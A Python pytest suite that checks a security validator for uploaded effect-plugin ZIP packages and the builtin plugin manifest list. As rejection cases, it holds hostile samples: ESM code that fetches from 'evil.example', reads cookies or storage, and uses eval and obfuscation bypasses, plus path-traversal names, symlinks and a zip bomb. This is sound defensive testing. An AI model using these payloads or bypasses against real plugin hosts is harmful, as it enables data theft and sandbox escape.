"""特效插件包静态安检与内置标准插件清单的单元测试。"""

import io
import json
import stat
import tracemalloc
from pathlib import Path
from zipfile import ZIP_DEFLATED, ZipFile, ZipInfo

import pytest

from platform_server.apps.assets.errors import (
    EffectPluginArchiveInvalid,
    EffectPluginManifestInvalid,
    EffectPluginSecurityRejected,
)
from platform_server.apps.assets.schemas.effect_plugin import (
    EffectPluginManifestIn,
)
from platform_server.apps.assets.services import builtin_plugins
from platform_server.apps.assets.services.builtin_plugins import (
    builtin_plugin_id,
    builtin_version_id,
    load_builtin_effect_plugin_manifests,
)
from platform_server.apps.assets.services.plugin_security import (
    MAX_ARCHIVE_BYTES,
    MAX_ESM_BYTES,
    MAX_FILE_COUNT,
    MAX_GLSL_BYTES,
    MAX_SINGLE_FILE_BYTES,
    validate_plugin_archive,
)

VALID_PNG = b"\x89PNG\r\n\x1a\n" + b"\x00" * 16  # 合法 PNG 魔数测试字节
VALID_JPEG = b"\xff\xd8\xff\xe0" + b"\x00" * 16  # 合法 JPEG 魔数测试字节
VALID_WEBP = b"RIFF\x24\x00\x00\x00WEBP" + b"\x00" * 16  # 合法 WEBP 测试字节
# 合法顶点着色器
VALID_VERT = "void main() { gl_Position = vec4(position, 1.0); }"
VALID_FRAG = "void main() { gl_FragColor = vec4(1.0); }"  # 合法片元着色器
VALID_ESM = (  # 合法 ESM 插件入口示例
    "export default function createEffectPlugin() {\n"
    "  return { mount() {}, update() {}, dispose() {} }\n"
    "}\n"
)


def _make_zip(
    files: dict[str, bytes | str],
    *,
    directories: tuple[str, ...] = (),
) -> bytes:
    """打包内存中的压缩插件包字节串。Args: files, directories。"""
    buffer = io.BytesIO()
    with ZipFile(buffer, "w", compression=ZIP_DEFLATED) as archive:
        for directory in directories:
            archive.writestr(directory, b"")
        for path, content in files.items():
            raw = (
                content.encode("utf-8") if isinstance(content, str) else content
            )
            archive.writestr(path, raw)
    return buffer.getvalue()


def _base_manifest(
    *,
    slug: str = "acme.demo-effect",
    runtime: str = "shader",
    entry: str = "shader.json",
    thumbnail: str = "",
) -> dict[str, object]:
    """构造测试用基础插件清单字典。Args: slug, runtime, entry, thumbnail。"""
    return {
        "apiVersion": 1,
        "slug": slug,
        "name": "演示特效插件",
        "version": "1.0.0",
        "category": "fluid",
        "runtime": runtime,
        "entry": entry,
        "thumbnail": thumbnail,
        "configSchema": {
            "groups": [{"key": "base", "label": "基础"}],
            "fields": [
                {
                    "key": "color",
                    "label": "颜色",
                    "group": "base",
                    "type": "color",
                    "default": "#00e5ff",
                }
            ],
        },
    }


def _valid_shader_spec() -> dict[str, object]:
    """构造合法的着色器插件规格字典。"""
    return {
        "geometry": {"kind": "cylinder", "radiusTop": 1, "height": 2},
        "material": {
            "vertexShader": "shaders/main.vert.glsl",
            "fragmentShader": "shaders/main.frag.glsl",
        },
        "uniforms": {
            "uColor": {"type": "color", "source": "$config.color"},
        },
    }


def test_builtin_effect_plugin_manifests_all_validate() -> None:
    """验证内置特效插件清单全部通过校验且标识生成稳定。"""
    manifests = load_builtin_effect_plugin_manifests()
    assert len(manifests) == 5
    slugs: set[str] = set()
    for raw in manifests:
        parsed = EffectPluginManifestIn.model_validate(raw)
        slugs.add(parsed.slug)
    assert slugs == {
        "builtin.airflow",
        "builtin.thermal",
        "builtin.mechanics",
        "builtin.holo-floor",
        "builtin.material-theme-xray",
    }
    assert builtin_plugin_id("builtin.airflow") == builtin_plugin_id(
        "builtin.airflow"
    )
    assert builtin_version_id("builtin.airflow", "1.0.0") != builtin_version_id(
        "builtin.airflow", "2.0.0"
    )


def test_builtin_catalog_loader_rejects_non_list_and_skips_non_dicts(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """验证内置目录加载器拒绝非数组并跳过非对象项。

    Args: tmp_path, monkeypatch。
    """
    bad_catalog = tmp_path / "bad.json"
    bad_catalog.write_text('{"not": "a-list"}', encoding="utf-8")
    monkeypatch.setattr(builtin_plugins, "_CATALOG_PATH", bad_catalog)
    with pytest.raises(ValueError, match="JSON 数组"):
        load_builtin_effect_plugin_manifests()

    mixed_catalog = tmp_path / "mixed.json"
    mixed_catalog.write_text(
        '["ignored", 42, {"slug": "builtin.sample"}]', encoding="utf-8"
    )
    monkeypatch.setattr(builtin_plugins, "_CATALOG_PATH", mixed_catalog)
    loaded = load_builtin_effect_plugin_manifests()
    assert loaded == ({"slug": "builtin.sample"},)


def test_valid_shader_plugin_archive_with_images_and_dirs_passes() -> None:
    """验证含图片资源与目录项的合法着色器插件包通过安检。"""
    archive = _make_zip(
        {
            "plugin.json": json.dumps(_base_manifest(thumbnail="thumb.png")),
            "shader.json": json.dumps(_valid_shader_spec()),
            "shaders/main.vert.glsl": VALID_VERT,
            "shaders/main.frag.glsl": VALID_FRAG,
            "thumb.png": VALID_PNG,
            "assets/preview.jpg": VALID_JPEG,
            "assets/mask.webp": VALID_WEBP,
            "README.md": "# demo",
        },
        directories=("shaders/", "assets/"),
    )
    bundle = validate_plugin_archive(archive)
    assert bundle.manifest.slug == "acme.demo-effect"
    assert len(bundle.files) == 8
    assert bundle.warnings == ()
    assert bundle.package_size_bytes == len(archive)


def test_valid_declarative_and_builtin_prefix_override_pass() -> None:
    """验证声明式插件包及允许内置前缀覆写时通过安检。"""
    archive = _make_zip(
        {
            "plugin.json": json.dumps(
                _base_manifest(
                    slug="builtin.custom-flow",
                    runtime="declarative",
                    entry="template.json",
                )
            ),
            "template.json": json.dumps({"targetKind": "airflow"}),
        }
    )
    bundle = validate_plugin_archive(archive, allow_builtin_prefix=True)
    assert bundle.manifest.runtime == "declarative"
    assert bundle.warnings == ()


def test_valid_esm_plugin_strips_comments_before_scanning() -> None:
    """验证 ESM 插件安检忽略注释中的敏感词。"""
    archive = _make_zip(
        {
            "plugin.json": json.dumps(
                _base_manifest(runtime="esm", entry="entry.mjs")
            ),
            "entry.mjs": (
                "// fetch('/commented') window.location\n"
                "/* eval('ignored'); localStorage.getItem('x'); */\n"
                f"{VALID_ESM}"
            ),
        }
    )
    bundle = validate_plugin_archive(archive)
    assert bundle.manifest.runtime == "esm"
    assert len(bundle.warnings) == 1


@pytest.mark.parametrize(
    "bad_code",
    [
        "export default function f(){ fetch('/x'); }",
        "export default function f(){ return window.location; }",
        "export default function f(){ return document.cookie; }",
        "export default function f(){ return globalThis; }",
        "export default function f(){ return self; }",
        "export default function f(){ return localStorage.getItem('t'); }",
        "export default function f(){ return sessionStorage.getItem('t'); }",
        "export default function f(){ return indexedDB; }",
        "export default function f(){ return cookie; }",
        "export default function f(){ return new XMLHttpRequest(); }",
        "export default function f(){ return new WebSocket('ws://x'); }",
        "export default function f(){ return new EventSource('/e'); }",
        "export default function f(){ navigator.sendBeacon('/b'); }",
        "export default function f(){ eval('1+1'); }",
        "export default function f(){ return Function('return 1')(); }",
        "import x from 'https://evil.test/x.js'; export default function f(){}",
        "export default function f(){ return import('./x.mjs'); }",
        "export default function f(){ return new Worker('a.js'); }",
        "export default function f(){ return new SharedWorker('a.js'); }",
        "export default function f(){ importScripts('a.js'); }",
        "export default function f(){ return ({}).__proto__; }",
        "export default function f(){ return x.constructor.constructor(); }",
        "export default function f(){ return Object.prototype['x']; }",
        "function missingDefault() { return {}; }",
    ],
    ids=[
        "fetch",
        "window",
        "document",
        "globalThis",
        "self",
        "localStorage",
        "sessionStorage",
        "indexedDB",
        "cookie",
        "xhr",
        "websocket",
        "eventsource",
        "sendbeacon",
        "eval",
        "function-ctor",
        "static-import",
        "dynamic-import",
        "worker",
        "shared-worker",
        "import-scripts",
        "dunder-proto",
        "ctor-ctor",
        "prototype-bracket",
        "missing-export-default",
    ],
)
def test_esm_security_scanner_rejects_forbidden_apis(bad_code: str) -> None:
    """验证 ESM 插件安检拦截禁用接口与危险语法。Args: bad_code。"""
    archive = _make_zip(
        {
            "plugin.json": json.dumps(
                _base_manifest(runtime="esm", entry="entry.mjs")
            ),
            "entry.mjs": bad_code,
        }
    )
    with pytest.raises(EffectPluginSecurityRejected):
        validate_plugin_archive(archive)


def test_esm_scanner_rejects_oversized_and_non_utf8_entry() -> None:
    """验证 ESM 插件安检拒绝超限及非 UTF-8 入口文件。"""
    oversized = _make_zip(
        {
            "plugin.json": json.dumps(
                _base_manifest(runtime="esm", entry="entry.mjs")
            ),
            "entry.mjs": (
                "export default function f(){}\n" + "a" * MAX_ESM_BYTES
            ),
        }
    )
    with pytest.raises(EffectPluginSecurityRejected, match="KiB"):
        validate_plugin_archive(oversized)

    non_utf8 = _make_zip(
        {
            "plugin.json": json.dumps(
                _base_manifest(runtime="esm", entry="entry.mjs")
            ),
            "entry.mjs": b"\xff\xfe\x00export default function f(){}",
        }
    )
    with pytest.raises(EffectPluginSecurityRejected, match="UTF-8"):
        validate_plugin_archive(non_utf8)


def test_archive_rejects_empty_oversized_and_corrupt_zip() -> None:
    """验证插件包安检拒绝空包、超限包与损坏压缩包。"""
    with pytest.raises(EffectPluginArchiveInvalid, match="插件包为空"):
        validate_plugin_archive(b"")

    with pytest.raises(EffectPluginArchiveInvalid, match="5 MiB"):
        validate_plugin_archive(b"0" * (MAX_ARCHIVE_BYTES + 1))

    with pytest.raises(EffectPluginArchiveInvalid, match="无法解析"):
        validate_plugin_archive(b"not-a-valid-zip-stream")


@pytest.mark.parametrize(
    "bad_path",
    [
        "../escape.txt",
        "/etc/passwd.json",
        "a\\b.json",
        "bad\x00name.json",
        "sub/../../escape.json",
        ".",
        "__MACOSX/plugin.json",
        ".hidden.json",
        "sub/.DS_Store",
    ],
    ids=[
        "parent-prefix",
        "absolute",
        "backslash",
        "nul-byte",
        "nested-traversal",
        "dot-only",
        "macosx-meta",
        "hidden-root",
        "hidden-nested",
    ],
)
def test_archive_rejects_unsafe_member_paths(bad_path: str) -> None:
    """验证插件包安检拒绝各类不安全成员路径。Args: bad_path。"""
    archive = _make_zip(
        {
            "plugin.json": json.dumps(_base_manifest()),
            bad_path: "bad",
        }
    )
    with pytest.raises(EffectPluginArchiveInvalid):
        validate_plugin_archive(archive)


def test_archive_rejects_symlink_duplicate_path_and_bad_extension() -> None:
    """验证插件包安检拒绝符号链接、重复路径与非法扩展名。"""
    buffer = io.BytesIO()
    with ZipFile(buffer, "w", compression=ZIP_DEFLATED) as archive:
        link_info = ZipInfo("link.json")
        link_info.external_attr = (stat.S_IFLNK | 0o777) << 16
        archive.writestr(link_info, "plugin.json")
    with pytest.raises(EffectPluginArchiveInvalid, match="符号链接"):
        validate_plugin_archive(buffer.getvalue())

    dup_buffer = io.BytesIO()
    with ZipFile(dup_buffer, "w", compression=ZIP_DEFLATED) as archive:
        archive.writestr("shaders/a.glsl", VALID_VERT)
        archive.writestr("shaders/./a.glsl", VALID_VERT)
    with pytest.raises(EffectPluginArchiveInvalid, match="重复路径"):
        validate_plugin_archive(dup_buffer.getvalue())

    bad_ext = _make_zip(
        {
            "plugin.json": json.dumps(_base_manifest()),
            "script.js": "console.log(1)",
        }
    )
    with pytest.raises(EffectPluginArchiveInvalid, match="不允许的文件类型"):
        validate_plugin_archive(bad_ext)


def test_archive_rejects_file_count_single_size_and_total_uncompressed() -> (
    None
):
    """验证插件包安检拒绝文件数、单文件体积及总大小超限。"""
    too_many = _make_zip(
        {f"f{index}.md": "x" for index in range(MAX_FILE_COUNT + 1)}
    )
    with pytest.raises(EffectPluginArchiveInvalid, match="文件数量"):
        validate_plugin_archive(too_many)

    too_big_file = _make_zip(
        {"huge.md": b"a" * (MAX_SINGLE_FILE_BYTES + 1)},
    )
    with pytest.raises(EffectPluginArchiveInvalid, match="单文件体积"):
        validate_plugin_archive(too_big_file)

    chunk = b"a" * (1_800_000)
    too_big_total = _make_zip({f"part{index}.md": chunk for index in range(6)})
    with pytest.raises(EffectPluginArchiveInvalid, match="解压后总大小"):
        validate_plugin_archive(too_big_total)


@pytest.mark.parametrize(
    ("filename", "payload", "expected_msg"),
    [
        ("bad.png", b"not-a-png", "PNG"),
        ("bad.jpg", b"not-a-jpeg", "JPEG"),
        ("bad.jpeg", b"\xff\xd8\x00", "JPEG"),
        ("short.webp", b"RIFF", "WEBP"),
        ("bad-riff.webp", b"XXXX1234WEBP", "WEBP"),
        ("bad-webp.webp", b"RIFF1234XXXX", "WEBP"),
    ],
    ids=[
        "png-magic",
        "jpg-magic",
        "jpeg-magic",
        "webp-short",
        "webp-riff",
        "webp-tag",
    ],
)
def test_archive_rejects_spoofed_image_headers(
    filename: str, payload: bytes, expected_msg: str
) -> None:
    """验证插件包安检拒绝伪造文件头的图片。

    Args: filename, payload, expected_msg。
    """
    archive = _make_zip(
        {
            "plugin.json": json.dumps(_base_manifest()),
            filename: payload,
        }
    )
    with pytest.raises(EffectPluginArchiveInvalid, match=expected_msg):
        validate_plugin_archive(archive)


def test_manifest_validation_errors_cover_missing_json_and_schema() -> None:
    """验证清单校验覆盖缺失、格式错误、非法字段与保留前缀。"""
    missing_manifest = _make_zip({"README.md": "hi"})
    with pytest.raises(EffectPluginManifestInvalid, match="缺少必需文件"):
        validate_plugin_archive(missing_manifest)

    invalid_json = _make_zip({"plugin.json": "{broken"})
    with pytest.raises(EffectPluginManifestInvalid, match="JSON 格式无效"):
        validate_plugin_archive(invalid_json)

    invalid_utf8 = _make_zip({"plugin.json": b"\xff\xfe"})
    with pytest.raises(EffectPluginManifestInvalid, match="JSON 格式无效"):
        validate_plugin_archive(invalid_utf8)

    bad_field = _base_manifest(slug="BAD SLUG")
    with pytest.raises(EffectPluginManifestInvalid, match="slug"):
        validate_plugin_archive(
            _make_zip({"plugin.json": json.dumps(bad_field)})
        )

    bad_model = _base_manifest()
    bad_model["tags"] = ["   "]
    with pytest.raises(EffectPluginManifestInvalid, match="标签长度"):
        validate_plugin_archive(
            _make_zip({"plugin.json": json.dumps(bad_model)})
        )

    reserved = _make_zip(
        {
            "plugin.json": json.dumps(
                _base_manifest(
                    slug="builtin.hijack", runtime="esm", entry="entry.mjs"
                )
            ),
            "entry.mjs": VALID_ESM,
        }
    )
    with pytest.raises(EffectPluginManifestInvalid, match="保留前缀"):
        validate_plugin_archive(reserved)


def test_runtime_files_reject_missing_entry_and_missing_thumbnail() -> None:
    """验证运行时文件校验拒绝空入口、缺失入口及缺失封面图。"""
    empty_entry = _make_zip(
        {"plugin.json": json.dumps(_base_manifest(entry=""))}
    )
    with pytest.raises(EffectPluginManifestInvalid, match="entry 路径不能为空"):
        validate_plugin_archive(empty_entry)

    missing_entry = _make_zip(
        {"plugin.json": json.dumps(_base_manifest(entry="missing.json"))}
    )
    with pytest.raises(EffectPluginManifestInvalid, match="entry 文件不存在"):
        validate_plugin_archive(missing_entry)

    missing_thumb = _make_zip(
        {
            "plugin.json": json.dumps(
                _base_manifest(
                    runtime="esm", entry="entry.mjs", thumbnail="cover.png"
                )
            ),
            "entry.mjs": VALID_ESM,
        }
    )
    with pytest.raises(EffectPluginManifestInvalid, match="封面图不存在"):
        validate_plugin_archive(missing_thumb)


@pytest.mark.parametrize(
    ("shader_spec", "expected_msg"),
    [
        ([], "JSON 对象"),
        ({"geometry": "box"}, "geometry.kind"),
        ({"geometry": {"kind": "pyramid"}}, "geometry.kind"),
        ({"geometry": {"kind": "box"}, "material": "bad"}, "material"),
        (
            {
                "geometry": {"kind": "box"},
                "material": {
                    "vertexShader": "missing.glsl",
                    "fragmentShader": "f.glsl",
                },
            },
            "vertexShader",
        ),
        (
            {
                "geometry": {"kind": "box"},
                "material": {
                    "vertexShader": "v.glsl",
                    "fragmentShader": 123,
                },
            },
            "fragmentShader",
        ),
    ],
    ids=[
        "non-dict-spec",
        "non-dict-geometry",
        "unsupported-geometry",
        "non-dict-material",
        "missing-vert",
        "non-str-frag",
    ],
)
def test_shader_runtime_rejects_malformed_shader_spec(
    shader_spec: object, expected_msg: str
) -> None:
    """验证着色器运行时拒绝异常规格定义。Args: shader_spec, expected_msg。"""
    archive = _make_zip(
        {
            "plugin.json": json.dumps(_base_manifest()),
            "shader.json": json.dumps(shader_spec),
            "v.glsl": VALID_VERT,
            "f.glsl": VALID_FRAG,
        }
    )
    with pytest.raises(EffectPluginManifestInvalid, match=expected_msg):
        validate_plugin_archive(archive)


def test_declarative_runtime_rejects_invalid_templates() -> None:
    """验证声明式运行时拒绝非法模板结构与未知目标类型。"""
    array_template = _make_zip(
        {
            "plugin.json": json.dumps(
                _base_manifest(runtime="declarative", entry="template.json")
            ),
            "template.json": "[]",
        }
    )
    with pytest.raises(EffectPluginManifestInvalid, match="JSON 对象"):
        validate_plugin_archive(array_template)

    bad_target = _make_zip(
        {
            "plugin.json": json.dumps(
                _base_manifest(runtime="declarative", entry="template.json")
            ),
            "template.json": json.dumps({"targetKind": "unknownKind"}),
        }
    )
    with pytest.raises(EffectPluginManifestInvalid, match="targetKind"):
        validate_plugin_archive(bad_target)


def test_shader_rejects_bad_glsl_and_smuggled_mjs() -> None:
    """验证着色器安检拒绝危险着色器代码及夹带脚本文件。"""
    shader_json = {
        "geometry": {"kind": "box"},
        "material": {"vertexShader": "v.glsl", "fragmentShader": "f.glsl"},
    }
    cases: list[tuple[bytes | str, str]] = [
        ("void main() { while(true) {} }", "while"),
        ("void main() { do { break; } }", "do-while"),
        ("vec4 helper() { return vec4(1.0); }", "main"),
        ("void main() {}\n" + "a" * MAX_GLSL_BYTES, "KiB"),
        (b"\xff\xfevoid main() {}", "UTF-8"),
    ]
    for bad_fragment, expected in cases:
        archive = _make_zip(
            {
                "plugin.json": json.dumps(_base_manifest()),
                "shader.json": json.dumps(shader_json),
                "v.glsl": VALID_VERT,
                "f.glsl": bad_fragment,
            }
        )
        with pytest.raises(EffectPluginSecurityRejected, match=expected):
            validate_plugin_archive(archive)

    smuggled_mjs = _make_zip(
        {
            "plugin.json": json.dumps(_base_manifest()),
            "shader.json": json.dumps(shader_json),
            "v.glsl": VALID_VERT,
            "f.glsl": VALID_FRAG,
            "sneaky.mjs": VALID_ESM,
        }
    )
    with pytest.raises(EffectPluginSecurityRejected, match="\\.mjs"):
        validate_plugin_archive(smuggled_mjs)


def test_esm_scanner_blocks_comment_string_and_syntax_bypasses() -> None:
    """验证伪注释、大小写脚本后缀及语法变形无法绕过安检。"""
    bypasses = [
        'const a = "/*"; fetch("https://evil.example"); const b = "*/";\n'
        + VALID_ESM,
        'const u = "https://"; fetch(u + "evil.example");\n' + VALID_ESM,
        "const g = win\\u0064ow;\n" + VALID_ESM,
        "const F = (() => {}).constructor;\n" + VALID_ESM,
        'export default () => ({ mount() { (0, eval)("1"); } });',
        VALID_ESM + ';import"https://evil.example/x.mjs";',
    ]
    for payload in bypasses:
        archive = _make_zip(
            {
                "plugin.json": json.dumps(
                    _base_manifest(runtime="esm", entry="entry.mjs")
                ),
                "entry.mjs": payload,
            }
        )
        with pytest.raises(EffectPluginSecurityRejected):
            validate_plugin_archive(archive)

    upper_mjs = _make_zip(
        {
            "plugin.json": json.dumps(
                _base_manifest(runtime="declarative", entry="template.json")
            ),
            "template.json": json.dumps({"targetKind": "airflow"}),
            "payload.MJS": 'fetch("https://evil.example");',
        }
    )
    with pytest.raises(EffectPluginSecurityRejected, match="\\.mjs"):
        validate_plugin_archive(upper_mjs)

    secondary_mjs = _make_zip(
        {
            "plugin.json": json.dumps(
                _base_manifest(runtime="esm", entry="entry.mjs")
            ),
            "entry.mjs": VALID_ESM,
            "helper.mjs": 'fetch("https://evil.example");',
        }
    )
    with pytest.raises(EffectPluginSecurityRejected):
        validate_plugin_archive(secondary_mjs)


def test_example_plugins_pass_hardened_security_scan() -> None:
    """验证仓库内置示例特效插件全部通过安全扫描。"""
    repo_root = Path(__file__).resolve().parents[5]
    examples_root = repo_root / "examples" / "effect-plugins"
    for plugin_dir in sorted(examples_root.iterdir()):
        if not plugin_dir.is_dir():
            continue
        files: dict[str, bytes | str] = {
            path.relative_to(plugin_dir).as_posix(): path.read_bytes()
            for path in plugin_dir.rglob("*")
            if path.is_file()
        }
        bundle = validate_plugin_archive(_make_zip(files))
        assert bundle.manifest.slug


def test_zip_bomb_is_rejected_with_bounded_memory() -> None:
    """验证高压缩比插件包在读取阶段被体积上限拒绝。"""
    buf = io.BytesIO()
    with ZipFile(buf, "w", compression=ZIP_DEFLATED, compresslevel=9) as zf:
        zf.writestr("bomb.md", b"\x00" * (20 * 1024 * 1024))
    bomb = buf.getvalue()
    tracemalloc.start()
    try:
        with pytest.raises(EffectPluginArchiveInvalid, match="2 MiB"):
            validate_plugin_archive(bomb)
        _, peak = tracemalloc.get_traced_memory()
    finally:
        tracemalloc.stop()
    assert peak < 8 * 1024 * 1024
